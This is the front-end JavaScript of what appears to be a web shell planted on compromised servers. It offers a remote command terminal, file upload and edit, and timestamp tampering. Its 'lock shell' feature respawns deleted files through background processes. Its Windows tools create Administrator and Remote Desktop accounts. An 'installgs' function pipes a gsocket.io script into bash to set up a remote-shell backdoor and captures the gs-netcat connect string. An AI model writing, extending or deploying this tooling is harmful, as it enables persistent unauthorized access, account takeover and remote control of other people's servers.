                terminalDir = fmDir;
                updateTerminalPrompt();
                const output = document.getElementById('terminal-output');
                output.innerHTML += `<div class="text-green-400">🔄 Synced FM → Terminal: ${fmDir}</div>`;
                output.scrollTop = output.scrollHeight;
                showToast(`✅ Synced FM → Terminal: ${fmDir}`, 'success');
                checkSyncStatus();
            } else {
                showToast('Sync failed: ' + (data.error || 'Unknown error'), 'error');
            }
        })
        .catch(err => {
            showToast('Sync failed: ' + err.message, 'error');
        });
}

function syncTerminalToFM() {
    const termDir = terminalDir;
    if (!termDir) {
        showToast('Terminal directory not available', 'error');
        return;
    }
    loadDir(termDir);
    const output = document.getElementById('terminal-output');
    output.innerHTML += `<div class="text-blue-400">🔄 Synced Terminal → FM: ${termDir}</div>`;
    output.scrollTop = output.scrollHeight;
    showToast(`✅ Synced Terminal → FM: ${termDir}`, 'success');
    checkSyncStatus();
}

function clearTerminal() {
    document.getElementById('terminal-output').innerHTML = '';
}

function executeCommand(e) {
    e.preventDefault();
    const input = document.getElementById('command-input');
    const command = input.value.trim();
    if (!command) return;
    const formData = new FormData();
    formData.append('command', command);
    formData.append('dir', terminalDir);
    const output = document.getElementById('terminal-output');
    if (isWindows) {
        output.innerHTML += `<div class="prompt"><span class="text-green-400">${terminalDir.replace(/\\/g, '/')}></span> ${command}</div>`;
    } else {
        output.innerHTML += `<div class="prompt"><span class="text-green-400">${terminalDir.split('/').pop() || '/'}$</span> ${command}</div>`;
    }
    fetch('?action=execute', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.success) {
            if (data.changed_dir || command.startsWith('cd ') || (isWindows && command.toLowerCase().startsWith('cd '))) {
                terminalDir = data.dir;
                updateTerminalPrompt();
            }
            output.innerHTML += `<div class="output">${data.output}</div>`;
            document.getElementById('exec-method').textContent = data.method;
            document.getElementById('exec-method').className = data.return_var === 0 ?
                'text-xs px-2 py-1 bg-green-900/30 text-green-400 rounded' :
                'text-xs px-2 py-1 bg-red-900/30 text-red-400 rounded';
        } else {
            output.innerHTML += `<div class="error">Error: ${data.error}</div>`;
        }
        output.scrollTop = output.scrollHeight;
        input.value = '';
        input.focus();
        checkSyncStatus();
    })
    .catch(err => {
        output.innerHTML += `<div class="error">Network error: ${err.message}</div>`;
        output.scrollTop = output.scrollHeight;
    });
}

function quickCommand(cmd) {
    document.getElementById('command-input').value = cmd;
    document.getElementById('command-input').focus();
    setTimeout(() => {
        const event = new Event('submit', { cancelable: true });
        document.querySelector('#terminal-content form').dispatchEvent(event);
    }, 100);
}

// ============================================
// DRAG & DROP UPLOAD
// ============================================
function setupDragDrop() {
    const dropZone = document.getElementById('drop-zone');
    if (!dropZone) return;
    dropZone.removeEventListener('dragenter', handleDragEnter);
    dropZone.removeEventListener('dragover', handleDragOver);
    dropZone.removeEventListener('dragleave', handleDragLeave);
    dropZone.removeEventListener('drop', handleDrop);
    dropZone.addEventListener('dragenter', handleDragEnter);
    dropZone.addEventListener('dragover', handleDragOver);
    dropZone.addEventListener('dragleave', handleDragLeave);
    dropZone.addEventListener('drop', handleDrop);
}

function handleDragEnter(e) {
    e.preventDefault();
    e.stopPropagation();
    document.getElementById('drop-zone').classList.add('drag-over');
}

function handleDragOver(e) {
    e.preventDefault();
    e.stopPropagation();
    document.getElementById('drop-zone').classList.add('drag-over');
}

function handleDragLeave(e) {
    e.preventDefault();
    e.stopPropagation();
    const dropZone = document.getElementById('drop-zone');
    const rect = dropZone.getBoundingClientRect();
    const x = e.clientX;
    const y = e.clientY;
    if (x < rect.left || x > rect.right || y < rect.top || y > rect.bottom) {
        dropZone.classList.remove('drag-over');
    }
}

function handleDrop(e) {
    e.preventDefault();
    e.stopPropagation();
    document.getElementById('drop-zone').classList.remove('drag-over');
    const files = e.dataTransfer.files;
    if (files.length > 0) {
        uploadDroppedFiles(files);
    }
}

function uploadDroppedFiles(files) {
    const maxSize = 100 * 1024 * 1024;
    const validFiles = [];
    const errors = [];
    for (let i = 0; i < files.length; i++) {
        const file = files[i];
        if (file.size > maxSize) {
            errors.push(`${file.name}: File too large (max 100MB)`);
        } else {
            validFiles.push(file);
        }
    }
    if (errors.length > 0) {
        showToast('⚠️ Some files were skipped:<br>' + errors.slice(0, 3).join('<br>'), 'warning', true);
    }
    if (validFiles.length === 0) {
        if (errors.length === 0) {
            showToast('No files to upload', 'info');
        }
        return;
    }
    showToast(`📤 Uploading ${validFiles.length} file(s)...`, 'info');
    const formData = new FormData();
    for (let i = 0; i < validFiles.length; i++) {
        formData.append('file[]', validFiles[i]);
    }
    formData.append('dir', currentDir);
    fetch('?action=upload', {
        method: 'POST',
        body: formData
    })
    .then(res => res.json())
    .then(data => {
        if (data.error) {
            let errorMsg = data.error;
            if (data.results && data.results.errors && data.results.errors.length > 0) {
                errorMsg += '<br>' + data.results.errors.slice(0, 3).join('<br>');
                if (data.results.errors.length > 3) {
                    errorMsg += `<br>...and ${data.results.errors.length - 3} more`;
                }
            }
            showToast(errorMsg, 'error', true);
        } else {
            const results = data.results || {};
            let successMsg = `✅ ${results.success || 0} file(s) uploaded successfully`;
            if (results.failed && results.failed > 0) {
                successMsg += `<br>❌ ${results.failed} failed`;
                if (results.errors && results.errors.length > 0) {
                    successMsg += '<br>' + results.errors.slice(0, 3).join('<br>');
                }
            }
            showToast(successMsg, results.failed > 0 ? 'warning' : 'success', true);
            loadDir(currentDir);
        }
    })
    .catch(err => {
        showToast('Upload failed: ' + err.message, 'error', true);
    });
}

document.getElementById('file-upload').addEventListener('change', function(e) {
    if (!this.files.length) return;
    uploadDroppedFiles(this.files);
    this.value = '';
});

// ============================================
// SHELL LOCK & UNLOCK FUNCTIONS
// ============================================
function lockShell(path, isDir) {
    const type = isDir ? 'folder' : 'file';
    if (!confirm(`🔒 Lock ${type} with background process?\n\n${isDir ? 'Folder: Will be recreated if deleted' : 'File: Will be restored if deleted'}`)) return;
    
    const formData = new FormData();
    formData.append('path', decodeURIComponent(path));
    
    showToast(`Locking ${type} with background process...`, 'info');
    
    fetch('?action=lockshell', {
        method: 'POST',
        body: formData
    })
    .then(res => {
        // Cek response text dulu
        return res.text().then(text => {
            try {
                return JSON.parse(text);
            } catch(e) {
                // Jika tidak bisa parse JSON, tapi response sukses (200)
                if (res.ok) {
                    return { success: true, message: 'Locked successfully', shell_locked: true };
                }
                throw new Error('Invalid response: ' + text.substring(0, 100));
            }
        });
    })
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            const typeLabel = data.is_dir ? 'Folder' : 'File';
            showToast(`✅ ${typeLabel} locked with background process`, 'success');
            loadDir(currentDir);
        }
    })
    .catch(err => {
        console.error('Lock error:', err);
        // Coba cek status lock
        showToast('Lock may have succeeded, refreshing...', 'info');
        loadDir(currentDir);
    });
}

function unlockShell(path, isDir) {
    const type = isDir ? 'folder' : 'file';
    if (!confirm(`🔓 Unlock ${type}?\n\nThis will stop the background process.`)) return;
    
    const formData = new FormData();
    formData.append('path', decodeURIComponent(path));
    
    showToast(`Unlocking ${type}...`, 'info');
    
    fetch('?action=unlockshell', {
        method: 'POST',
        body: formData
    })
    .then(res => {
        return res.text().then(text => {
            try {
                return JSON.parse(text);
            } catch(e) {
                if (res.ok) {
                    return { success: true, message: 'Unlocked successfully', shell_locked: false };
                }
                throw new Error('Invalid response: ' + text.substring(0, 100));
            }
        });
    })
    .then(data => {
        if (data.error) {
            showToast(data.error, 'error');
        } else {
            const typeLabel = data.is_dir ? 'Folder' : 'File';
            showToast(`✅ ${typeLabel} unlocked successfully`, 'success');
            loadDir(currentDir);
        }
    })
    .catch(err => {
        console.error('Unlock error:', err);
        showToast('Unlock may have succeeded, refreshing...', 'info');
        loadDir(currentDir);
    });
}

// ============================================
// MOVE, COPY FUNCTIONS
// ============================================
function moveSelected() {
    if (selectedFiles.size === 0) {
        showToast('No files selected', 'warning');
        return;
    }
    showDirPicker('Move selected items', function(destPath) {
        const sources = Array.from(selectedFiles);
        const formData = new FormData();
        formData.append('sources', JSON.stringify(sources));
        formData.append('destination', destPath);
        showToast(`Moving ${sources.length} item(s)...`, 'info');
        fetch('?action=move', {
            method: 'POST',
            body: formData
        })
        .then(res => res.json())
        .then(data => {
            if (data.success) {
                let message = `✅ Moved ${data.results?.success || 0} item(s)`;
                if (data.results?.failed > 0) {
                    message += `, ❌ ${data.results.failed} failed`;
                    if (data.results.errors && data.results.errors.length) {
                        showToast(message + '<br>' + data.results.errors.slice(0, 3).join('<br>'), 'warning', true);
                    } else {
                        showToast(message, 'warning');
                    }
                } else {
                    showToast(message, 'success');
                }
                selectedFiles.clear();
                updateSelectedCount();
                loadDir(currentDir);
            } else {
                showToast(data.error || 'Move failed', 'error');
            }
        })
        .catch(err => {
            showToast('Move failed: ' + err.message, 'error');
        });
    });
}

function copySelected() {
    if (selectedFiles.size === 0) {
        showToast('No files selected', 'warning');
        return;
    }
    showDirPicker('Copy selected items', function(destPath) {
        const sources = Array.from(selectedFiles);
        const formData = new FormData();
        formData.append('sources', JSON.stringify(sources));
        formData.append('destination', destPath);
        showToast(`Copying ${sources.length} item(s)...`, 'info');
        fetch('?action=copy', {
            method: 'POST',
            body: formData
        })
        .then(res => res.json())
        .then(data => {
            if (data.success) {
                let message = `✅ Copied ${data.results?.success || 0} item(s)`;
                if (data.results?.failed > 0) {
                    message += `, ❌ ${data.results.failed} failed`;
                    if (data.results.errors && data.results.errors.length) {
                        showToast(message + '<br>' + data.results.errors.slice(0, 3).join('<br>'), 'warning', true);
                    } else {
                        showToast(message, 'warning');
                    }
                } else {
                    showToast(message, 'success');
                }
                loadDir(currentDir);
            } else {
                showToast(data.error || 'Copy failed', 'error');
            }
        })
        .catch(err => {
            showToast('Copy failed: ' + err.message, 'error');
        });
    });
}

// ============================================
// DIRECTORY PICKER
// ============================================
function showDirPicker(title, callback) {
    dirPickerCallback = callback;
    document.getElementById('dir-picker-title').textContent = title;
    document.getElementById('dest-directory').value = currentDir;
    document.getElementById('dest-browser').classList.add('hidden');
    document.getElementById('dir-picker-modal').classList.remove('hidden');
}

function closeDirPickerModal() {
    document.getElementById('dir-picker-modal').classList.add('hidden');
    dirPickerCallback = null;
}

function confirmDirPicker() {
    let destPath = document.getElementById('dest-directory').value;
    if (destPath && dirPickerCallback) {
        dirPickerCallback(destPath);
    }
    closeDirPickerModal();
}

function browseDestDirectory() {
    const browser = document.getElementById('dest-browser');
    if (browser.classList.contains('hidden')) {
        browser.classList.remove('hidden');
        let currentDest = document.getElementById('dest-directory').value;
        loadDestBrowserSimple(currentDest);
    } else {
        browser.classList.add('hidden');
    }
}

function loadDestBrowserSimple(dir) {
    document.getElementById('dest-breadcrumbs').innerHTML = dir;
    fetch(`?action=list&dir=${encodeURIComponent(dir)}`)
        .then(res => res.json())
        .then(data => {
            if (data.error) {
                showToast(data.error, 'error');
                return;
            }
            let html = '';
            let parentDir = dir;
            let lastSlash = dir.lastIndexOf('/');
            if (lastSlash > 0) {
                parentDir = dir.substring(0, lastSlash);
            } else {
                parentDir = '/';
            }
            html += `<div class="p-2 hover:bg-gray-800 cursor-pointer flex items-center gap-2 border-b border-gray-700" onclick="loadDestBrowserSimple('${parentDir}')">
                        <i class="fas fa-level-up-alt text-yellow-500"></i>
                        <span>.. (Parent)</span>
                    </div>`;
            data.files.forEach(file => {
                if (file.type === 'dir') {
                    html += `<div class="p-2 hover:bg-gray-800 cursor-pointer flex items-center gap-2 border-b border-gray-700" onclick="loadDestBrowserSimple('${file.path}')">
                                ${file.icon}
                                <span>${escapeHtml(file.name)}</span>
                            </div>`;
                }
            });
            html += `<div class="p-2 bg-blue-900/30 cursor-pointer flex items-center gap-2 mt-2" onclick="selectThisDirSimple('${dir}')">
                        <i class="fas fa-check-circle text-green-400"></i>
                        <span class="text-green-400">✓ Select: ${escapeHtml(dir)}</span>
                    </div>`;
            document.getElementById('dest-files-list').innerHTML = html;
        })
        .catch(err => {
            showToast('Failed to load', 'error');
        });
}

function selectThisDirSimple(path) {
    document.getElementById('dest-directory').value = path;
    document.getElementById('dest-browser').classList.add('hidden');
}

function goUpDestDir() {
    let current = document.getElementById('dest-breadcrumbs').innerHTML;
    let lastSlash = current.lastIndexOf('/');
    let parent = lastSlash > 0 ? current.substring(0, lastSlash) : '/';
    loadDestBrowserSimple(parent);
}

// ============================================
// WINDOWS TOOLS FUNCTIONS
// ============================================
function toggleWindowsTools() {
    const dropdown = document.getElementById('windows-tools-dropdown');
    const arrow = document.getElementById('dropdown-arrow-windows');
    if (!dropdown) return;
    dropdown.classList.toggle('show');
    if (arrow) arrow.style.transform = dropdown.classList.contains('show') ? 'rotate(180deg)' : 'rotate(0deg)';
    if (dropdown.classList.contains('show')) {
        setTimeout(() => {
            document.addEventListener('click', function closeDropdown(e) {
                if (!dropdown.contains(e.target) && !e.target.closest('.dropdown') && !e.target.closest('[onclick*="toggleWindowsTools"]')) {
                    dropdown.classList.remove('show');
                    if (arrow) arrow.style.transform = 'rotate(0deg)';
                    document.removeEventListener('click', closeDropdown);
                }
            });
        }, 10);
    }
}

function runWindowsCommand(name, command) {
    const dropdown = document.getElementById('windows-tools-dropdown');
    if (dropdown) dropdown.classList.remove('show');
    const input = document.getElementById('command-input');
    if (input) {
        input.value = command;
        showToast(`Running: ${name}`, 'info');
        setTimeout(() => {
            const form = document.querySelector('#terminal-content form');
            if (form) form.dispatchEvent(new Event('submit', { cancelable: true }));
        }, 100);
    } else {
        showToast('Terminal not available', 'error');
    }
}

function showCreateUserModal() {
    const dropdown = document.getElementById('windows-tools-dropdown');
    if (dropdown) dropdown.classList.remove('show');
    const username = prompt('👤 Masukkan username baru:');
    if (!username) return;
    const password = prompt('🔐 Masukkan password untuk ' + username + ':');
    if (!password) return;
    const makeAdmin = confirm('Jadikan Administrator? (OK = Admin, Cancel = User biasa)');
    let cmd = `net user "${username}" "${password}" /add && net localgroup "Remote Desktop Users" "${username}" /add`;
    if (makeAdmin) cmd += ` && net localgroup Administrators "${username}" /add`;
    runWindowsCommand(`Create User: ${username}`, cmd);
}

function showResetPasswordModal() {
    const dropdown = document.getElementById('windows-tools-dropdown');
    if (dropdown) dropdown.classList.remove('show');
    const username = prompt('👤 Masukkan username yang akan direset password-nya:');
    if (!username) return;
    const password = prompt('🔐 Masukkan password baru untuk ' + username + ':');
    if (!password) return;
    runWindowsCommand(`Reset Password: ${username}`, `net user "${username}" "${password}"`);
}

function showAddAdminModal() {
    const dropdown = document.getElementById('windows-tools-dropdown');
    if (dropdown) dropdown.classList.remove('show');
    const username = prompt('👤 Masukkan username yang akan dijadikan Administrator:');
    if (!username) return;
    runWindowsCommand(`Make Admin: ${username}`, `net localgroup Administrators "${username}" /add && net localgroup "Remote Desktop Users" "${username}" /add && echo User ${username} has been added to Administrators and Remote Desktop Users groups`);
}

// ============================================
// LINUX TOOLS FUNCTIONS
// ============================================
function toggleLinuxTools() {
    const dropdown = document.getElementById('linux-tools-dropdown');
    const arrow = document.getElementById('dropdown-arrow-linux');
    if (!dropdown) return;
    dropdown.classList.toggle('show');
    if (arrow) arrow.style.transform = dropdown.classList.contains('show') ? 'rotate(180deg)' : 'rotate(0deg)';
    if (dropdown.classList.contains('show')) {
        setTimeout(() => {
            document.addEventListener('click', function closeDropdown(e) {
                if (!dropdown.contains(e.target) && !e.target.closest('.dropdown') && !e.target.closest('[onclick*="toggleLinuxTools"]')) {
                    dropdown.classList.remove('show');
                    if (arrow) arrow.style.transform = 'rotate(0deg)';
                    document.removeEventListener('click', closeDropdown);
                }
            });
        }, 10);
    }
}

function runLinuxCommand(name, command) {
    const dropdown = document.getElementById('linux-tools-dropdown');
    if (dropdown) dropdown.classList.remove('show');
    const input = document.getElementById('command-input');
    if (input) {
        input.value = command;
        showToast(`Running: ${name}`, 'info');
        setTimeout(() => {
            const form = document.querySelector('#terminal-content form');
            if (form) form.dispatchEvent(new Event('submit', { cancelable: true }));
        }, 100);
    } else {
        showToast('Terminal not available', 'error');
    }
}

function installgs() {
    const command = 'curl -fsSL https://gsocket.io/y | GS_OPTIONS="-l -i" bash';
    const input = document.getElementById('command-input');
    if (input) {
        input.value = command;
        showToast('Installing GS...', 'info');
        setTimeout(() => {
            const form = document.querySelector('#terminal-content form');
            if (form) form.dispatchEvent(new Event('submit', { cancelable: true }));
            setTimeout(() => {
                const output = document.getElementById('terminal-output');
                const match = output.innerText.match(/gs-netcat -s "[^"]+" -i/);
                if (match) {
                    const result = match[0];
                    const modalDiv = document.createElement('div');
                    modalDiv.className = 'gs-modal-overlay';
                    modalDiv.innerHTML = `
                        <div class="gs-modal-content">
                            <button class="gs-modal-close" onclick="this.closest('.gs-modal-overlay').remove()">&times;</button>
                            <div class="gs-modal-title">✅ GSocket Installed Successfully</div>
                            <div class="gs-modal-code">${escapeHtml(result)}</div>
                            <div class="gs-modal-buttons">
                                <div class="gs-modal-btn gs-modal-btn-copy" onclick="navigator.clipboard.writeText('${escapeHtml(result)}'); showToast('Copied to clipboard!', 'success'); this.closest('.gs-modal-overlay').remove()">📋 Copy</div>
                                <div class="gs-modal-btn gs-modal-btn-close" onclick="this.closest('.gs-modal-overlay').remove()">Close</div>
                            </div>
                        </div>
                    `;
                    document.body.appendChild(modalDiv);
                }
            }, 3000);
        }, 100);
    }
}

function uninstallgs() {
    const command = 'GS_UNDO=1 bash -c "$(curl -fsSL https://gsocket.io/y)"';
    const input = document.getElementById('command-input');
    if (input) {
        input.value = command;
        showToast('Uninstalling GS...', 'info');
        setTimeout(() => {
            const form = document.querySelector('#terminal-content form');
            if (form) form.dispatchEvent(new Event('submit', { cancelable: true }));
            setTimeout(() => {
                showToast('GS Uninstall completed', 'success');
            }, 5000);
        }, 100);
    }
}

// ============================================
// FILE MANAGER FUNCTIONS
// ============================================
function loadDir(dir = currentDir) {
    document.getElementById('loading').classList.remove('hidden');
    document.getElementById('empty-state').classList.add('hidden');
    document.getElementById('file-table').innerHTML = '';
    fetch(`?action=list&dir=${encodeURIComponent(dir)}`)
        .then(res => res.json())
        .then(data => {
            document.getElementById('loading').classList.add('hidden');
            if (data.error) {
                showToast(data.error, 'error');
                return;
            }
            currentDir = data.path;
            updateTerminalPrompt();
            document.getElementById('breadcrumbs').innerHTML = data.breadcrumbs;
            document.getElementById('disk-info').innerHTML = `
                <i class="fas fa-hdd mr-1"></i>
                <span class="text-green-400">${data.disk.used}</span> /
                <span>${data.disk.total}</span>
                <div class="inline-block w-32 ml-2">
                    <div class="progress-bar" style="width: ${data.disk.percent}%"></div>
                </div>
            `;
            const table = document.getElementById('file-table');
            const files = data.files;
            if (files.length === 0) {
                document.getElementById('empty-state').classList.remove('hidden');
                return;
            }
            let html = '';
            files.forEach(file => {
                const isSelected = selectedFiles.has(file.path);
                const date = new Date(file.modified * 1000);
                const isDir = file.type === 'dir';
                const perms = file.permissions || (isWindows ? 'rwx' : '0644');
                const isWritable = file.writable || false;
                const isShellLocked = file.shell_locked || false;
                const permissionClass = isShellLocked ? 'permission-locked' : (isWritable ? 'permission-writable' : '');
                const rowClass = isShellLocked ? (isDir ? 'file-row hover:bg-gray-800/50 folder-shell-locked' : 'file-row hover:bg-gray-800/50 file-shell-locked') : 'file-row hover:bg-gray-800/50';
                
                html += `
                    <tr class="${rowClass}" data-path="${encodeURIComponent(file.path)}">
                        <td class="p-3 text-center">
                            <input type="checkbox" class="file-check"
                                   ${isSelected ? 'checked' : ''}
                                   onchange="toggleSelect('${encodeURIComponent(file.path)}', this.checked)">
                        </td>
                        <td class="p-3 actions-cell">
                            <div class="flex items-center gap-3">
                                <div class="text-lg">${file.icon}</div>
                                <div>
                                    ${isDir ?
                                        `<button onclick="loadDir('${encodeURIComponent(file.path)}')" class="text-left hover:text-yellow-400 font-medium">
                                            ${escapeHtml(file.name)}
                                        </button>` :
                                        `<button onclick="openFile('${encodeURIComponent(file.path)}')" class="text-left hover:text-blue-400">
                                            ${escapeHtml(file.name)}
                                        </button>`
                                    }
                                    ${isShellLocked ? (isDir ? ' <span class="text-xs text-yellow-400">🔒</span>' : ' <span class="text-xs text-red-400">💀</span>') : ''}
                                </div>
                            </div>
                        </td>
                        <td class="p-3 text-gray-400 text-sm">${file.size_fmt}</td>
                        <td class="p-3 actions-cell">
                            <span class="permission-bits px-2 py-1 bg-gray-800 rounded text-xs font-mono ${permissionClass}"
                                  title="${isShellLocked ? (isDir ? 'Folder locked - Background process running' : 'File locked - Background process running') : isWritable ? 'Writable' : 'Non-writable'}"
                                  onclick="${isShellLocked ? `showToast('🔒 Item is locked! Unlock first to change permissions.', 'warning')` : `changePermissionsPrompt('${encodeURIComponent(file.path)}', '${perms}')`}">
                                ${perms}
                            </span>
                        </td>
                        <td class="p-3 text-gray-400 text-sm font-mono">
                            ${file.owner || '-'}/${file.group || '-'}
                        </td>
                        <td class="p-3 text-gray-400 text-sm">
                            <span title="${date.toLocaleString()}"
                                  onclick="changeTimestampPrompt('${encodeURIComponent(file.path)}', '${date.toISOString().split('T')[0]}')">
                                ${date.toLocaleDateString()}
                            </span>
                        </td>
                        <td class="p-3 actions-cell">
                            <div class="flex items-center gap-2 flex-wrap">
                                ${!isDir ? `
                                    <button onclick="downloadFile('${encodeURIComponent(file.path)}')" class="text-blue-400 hover:text-blue-300" title="Download">
                                        <i class="fas fa-download"></i>
                                    </button>
                                    ${['zip', 'rar', '7z', 'tar', 'gz'].includes(file.ext) ? `
                                        <button onclick="extractArchive('${encodeURIComponent(file.path)}')" class="text-green-400 hover:text-green-300" title="Extract">
                                            <i class="fas fa-expand-arrows-alt"></i>
                                        </button>
                                    ` : ''}
                                    <button onclick="${isShellLocked ? `showToast('🔒 Item is locked! Unlock first to edit.', 'warning')` : `editFile('${encodeURIComponent(file.path)}')`}" 
                                            class="${isShellLocked ? 'text-gray-500 cursor-not-allowed' : 'text-purple-400 hover:text-purple-300'}" 
                                            title="${isShellLocked ? 'Locked - Unlock to edit' : 'Edit'}">
                                        <i class="fas fa-edit"></i>
                                    </button>
                                ` : ''}
                                <button onclick="${isShellLocked ? `showToast('🔒 Item is locked! Unlock first to rename.', 'warning')` : `renameItem('${encodeURIComponent(file.path)}')`}" 
                                        class="${isShellLocked ? 'text-gray-500 cursor-not-allowed' : 'text-yellow-400 hover:text-yellow-300'}" 
                                        title="${isShellLocked ? 'Locked - Unlock to rename' : 'Rename'}">
                                    <i class="fas fa-i-cursor"></i>
                                </button>
                                ${isShellLocked ? `
                                    <button onclick="unlockShell('${encodeURIComponent(file.path)}', ${isDir})" class="shell-unlock-icon" title="Unlock (Stop Process & Restore)">
                                        <i class="fas fa-skull-crossbones"></i>
                                    </button>
                                ` : `
                                    <button onclick="lockShell('${encodeURIComponent(file.path)}', ${isDir})" class="shell-lock-icon" title="${isDir ? 'Lock Folder (Background Process)' : 'Lock File (Background Process)'}">
                                        <i class="fas fa-skull"></i>
                                    </button>
                                `}
                                <button onclick="${isShellLocked ? `showToast('🔒 Item is locked! Unlock first to view info.', 'warning')` : `showFileInfo('${encodeURIComponent(file.path)}')`}" 
                                        class="${isShellLocked ? 'text-gray-500 cursor-not-allowed' : 'text-gray-400 hover:text-gray-300'}" 
                                        title="${isShellLocked ? 'Locked - Unlock to view info' : 'Info'}">
                                    <i class="fas fa-info-circle"></i>
                                </button>
                                <button onclick="${isShellLocked ? `showToast('🔒 Item is locked! Unlock first to delete.', 'warning')` : `deleteItem('${encodeURIComponent(file.path)}')`}" 
                                        class="${isShellLocked ? 'text-gray-500 cursor-not-allowed' : 'text-red-400 hover:text-red-300'}" 
                                        title="${isShellLocked ? 'Locked - Unlock to delete' : 'Delete'}">
                                    <i class="fas fa-trash"></i>
                                </button>
                            </div>
                        </td>
                    </tr>
                `;
            });
            table.innerHTML = html;
            setTimeout(setupDragDrop, 100);
            checkSyncStatus();
        })
        .catch(err => {
            document.getElementById('loading').classList.add('hidden');
            showToast('Failed to load directory', 'error');
        });
}

// ============================================
// FILE OPERATIONS
// ============================================
function openFile(path) {
    fetch(`?action=view&file=${path}`)
        .then(res => res.json())
        .then(data => {
            if (data.error) {
                showToast(data.error, 'error');
                return;
            }
            if (data.is_image) {
                document.getElementById('modal-title').textContent = `${data.name} (${data.size})`;
                document.getElementById('modal-body').innerHTML = `
                    <div class="text-center">
                        <img src="?action=download&file=${encodeURIComponent(data.path)}"
                            class="max-w-full max-h-[70vh] mx-auto rounded-lg shadow-lg"
                            alt="${data.name}"
                            onerror="this.src='data:image/svg+xml,%3Csvg xmlns=\'http://www.w3.org/2000/svg\' viewBox=\'0 0 100 100\'%3E%3Crect width=\'100\' height=\'100\' fill=\'%23333\'%2F%3E%3Ctext x=\'50\' y=\'55\' font-family=\'Arial\' font-size=\'12\' fill=\'%23fff\' text-anchor=\'middle\'%3E⚠️ Failed to load%3C/text%3E%3C/svg%3E'; this.classList.add('bg-gray-800', 'p-8');">
                        <div class="mt-4 flex justify-center gap-2">
                            <button onclick="editFileRaw('${encodeURIComponent(data.path)}')" class="btn btn-warning">
                                <i class="fas fa-edit mr-2"></i> Edit Raw
                            </button>
                            <button onclick="downloadFile('${encodeURIComponent(data.path)}')" class="btn btn-primary">
                                <i class="fas fa-download mr-2"></i> Download
                            </button>
                            <button onclick="closeModal()" class="btn btn-secondary">Close</button>
                        </div>
                        <div class="mt-2 text-xs text-gray-500">
                            📁 ${data.name} • 💾 ${data.size} • 🔐 ${data.permissions}
                        </div>
                    </div>
                `;
                document.getElementById('modal').classList.remove('hidden');
            } else {
                editFile(path);
            }
        })
        .catch(err => {
            showToast('Cannot open file: ' + err.message, 'error');
        });
}

let aceEditor = null;
let currentFilePath = null;
let currentIsRaw = false;

function editFile(path, isRaw = false) {
    let url = `?action=view&file=${path}`;
    if (isRaw) url += '&raw=1';
    fetch(url)
        .then(res => res.json())
        .then(data => {
            if (data.error) {
                showToast(data.error, 'error');
                return;
            }
            currentFilePath = decodeURIComponent(path);
            currentIsRaw = isRaw;
            let content = data.content || '';
            let ext = data.ext || path.split('.').pop().toLowerCase();
            let aceMode = 'text';
            const modeMap = {
                'php': 'php', 'js': 'javascript', 'ts': 'typescript', 'jsx': 'javascript', 'tsx': 'typescript',
                'html': 'html', 'htm': 'html', 'css': 'css', 'scss': 'scss', 'sass': 'sass', 'less': 'less',
                'json': 'json', 'xml': 'xml', 'yaml': 'yaml', 'yml': 'yaml', 'md': 'markdown', 'sql': 'sql',
                'py': 'python', 'rb': 'ruby', 'go': 'golang', 'rs': 'rust', 'c': 'c_cpp', 'cpp': 'c_cpp',
                'h': 'c_cpp', 'hpp': 'c_cpp', 'java': 'java', 'kt': 'kotlin', 'swift': 'swift',
                'sh': 'sh', 'bash': 'sh', 'zsh': 'sh', 'bat': 'batch', 'ps1': 'powershell',
                'vue': 'vue', 'dockerfile': 'dockerfile', 'ini': 'ini', 'conf': 'ini',
                'txt': 'text', 'log': 'text', 'env': 'text', 'htaccess': 'apache_conf'
            };
            aceMode = modeMap[ext] || 'text';
            let warningHtml = '';
            let readonly = false;
            if (data.is_binary && !isRaw) {
                warningHtml = `
                    <div class="mb-3 p-3 bg-yellow-900/50 border border-yellow-600 rounded-lg text-yellow-200 text-sm">
                        <i class="fas fa-exclamation-triangle mr-2"></i>
                        <strong>⚠️ BINARY FILE DETECTED!</strong> Editing this file directly may corrupt it.
                        <button onclick="editFileRaw('${encodeURIComponent(data.path)}')" class="ml-3 text-yellow-300 underline">
                            Open as Raw Text anyway
                        </button>
                    </div>
                `;
                readonly = true;
            } else if (data.is_binary && isRaw) {
                warningHtml = `
                    <div class="mb-3 p-3 bg-red-900/50 border border-red-600 rounded-lg text-red-200 text-sm">
                        <i class="fas fa-skull-crossbones mr-2"></i>
                        <strong>⚠️ CRITICAL WARNING!</strong> You are editing a binary file in raw mode.
                        Any changes can permanently corrupt this file!
                    </div>
                `;
                readonly = false;
            }
            let editModeText = '';
            let badgeColor = '';
            if (data.is_binary && isRaw) {
                editModeText = '🔧 RAW BINARY MODE';
                badgeColor = 'bg-red-600';
            } else if (data.is_binary) {
                editModeText = '⚠️ BINARY FILE';
                badgeColor = 'bg-yellow-600';
            } else {
                editModeText = '✏️ EDIT MODE';
                badgeColor = 'bg-green-600';
            }
            let lines = content.split('\n').length;
            let chars = content.length;
            document.getElementById('modal-title').innerHTML = `
                <div class="flex items-center gap-3 flex-wrap">
                    <span class="px-2 py-1 rounded text-xs font-bold ${badgeColor}">${editModeText}</span>
                    <span class="font-mono">${escapeHtml(data.name)}</span>
                    <span class="text-xs text-gray-400">(${data.size})</span>
                </div>
            `;
            document.getElementById('modal-body').innerHTML = `
                <div class="h-full flex flex-col">
                    <div class="mb-3 flex justify-between items-center flex-wrap gap-2 p-2 bg-gray-800/50 rounded-lg border border-gray-700">
                        <div class="flex gap-2 flex-wrap">
                            <button onclick="toggleFullscreen()" class="btn btn-secondary text-xs py-1 px-2" title="Fullscreen (F11)">
                                <i class="fas fa-expand"></i> Fullscreen
                            </button>
                            <button onclick="saveFileAce()" class="btn btn-primary text-xs py-1 px-2">
                                <i class="fas fa-save mr-1"></i> Save
                            </button>
                            <button onclick="copyToClipboardAce()" class="btn btn-secondary text-xs py-1 px-2">
                                <i class="fas fa-copy mr-1"></i> Copy
                            </button>
                            <button onclick="undoAce()" class="btn btn-secondary text-xs py-1 px-2">
                                <i class="fas fa-undo"></i>
                            </button>
                            <button onclick="redoAce()" class="btn btn-secondary text-xs py-1 px-2">
                                <i class="fas fa-redo"></i>
                            </button>
                            <button onclick="findAce()" class="btn btn-secondary text-xs py-1 px-2" title="Find (Ctrl+F)">
                                <i class="fas fa-search"></i> Find
                            </button>
                            <button onclick="replaceAce()" class="btn btn-secondary text-xs py-1 px-2" title="Replace (Ctrl+H)">
                                <i class="fas fa-exchange-alt"></i> Replace
                            </button>
                        </div>
